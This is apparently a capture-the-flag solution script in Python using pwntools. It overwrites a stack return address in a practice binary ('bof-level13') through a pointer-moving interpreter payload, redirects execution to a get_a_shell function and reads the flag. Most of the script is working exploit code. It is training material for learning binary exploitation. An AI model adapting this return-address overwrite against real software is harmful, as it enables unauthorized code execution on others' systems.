#!/usr/bin/env python
from pwn import *

e = ELF('./bof-level13')
p = e.process()


# exploit the program!

# ">" moves the pointer to the right.
# so it's used 264 times to reach the return address.
# ",>" reads one byte of input into memory and then
# moves right. Repeating this 7 times allows for
# overwriting the 8-byte return address
# "[" is added to keep the program in a loop so it
# doesn't immediately exit before writing the address.
#   That was the EOF error I spent way too long trying to figure out :(

addr_get_a_shell = e.symbols['get_a_shell']

payload = b">" * 264 + b",>" * 7 + b"["

p.sendlineafter(b"bytes)\n", payload)
p.send(p64(addr_get_a_shell))

# get the flag
# p.interactive()

sleep(0.5)
p.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', p.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
